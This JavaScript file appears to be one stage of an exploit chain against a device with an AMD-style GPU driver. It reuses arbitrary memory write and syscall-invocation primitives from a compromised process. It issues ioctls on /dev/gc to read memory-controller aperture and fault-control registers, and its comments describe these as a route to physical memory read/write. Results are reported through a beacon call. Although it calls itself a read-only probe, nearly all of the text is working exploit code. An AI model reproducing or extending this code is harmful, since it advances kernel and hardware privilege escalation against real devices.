// probe357 — read-only diagnostic of the GMC default/fallback aperture.
// 0x296c/0x296d = MC_VM_SYSTEM_APERTURE_DEFAULT_ADDR_LSB/MSB (a PA page frame)
// 0x2848      = GCVM_L2_PROTECTION_FAULT_CNTL (read/write fault redirect bits)
// If the redirects are enabled, "set default PA + access an unmapped VA" is a
// physical read/write primitive. No unmapped access in this probe (safe).
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let defLSB = 0, defMSB = 0, fcntl = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyreg(reg) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, reg);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 7;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(x) { const s = native_context.stage.backing; return BigInt(stage_view.getUint32(x - s, true)) | (BigInt(stage_view.getUint32(x - s + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyreg(0x296c); return [FR('cLSB'), CL('c1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) return [RD('rLSB'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) { copyreg(0x296d); return [FR('cMSB'), CL('c3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) return [RD('rMSB'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 5) { copyreg(0x2848); return [FR('cCNTL'), CL('c5'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  return [RD('rCNTL'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) return false;
  if (R === 2) { defLSB = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 3) return false;
  if (R === 4) { defMSB = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 5) return false;
  fcntl = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P357', `fd=${fd}|defLSB=${h(defLSB)}|defMSB=${h(defMSB)}|fcntl=${h(fcntl)}|e${e}`);
}
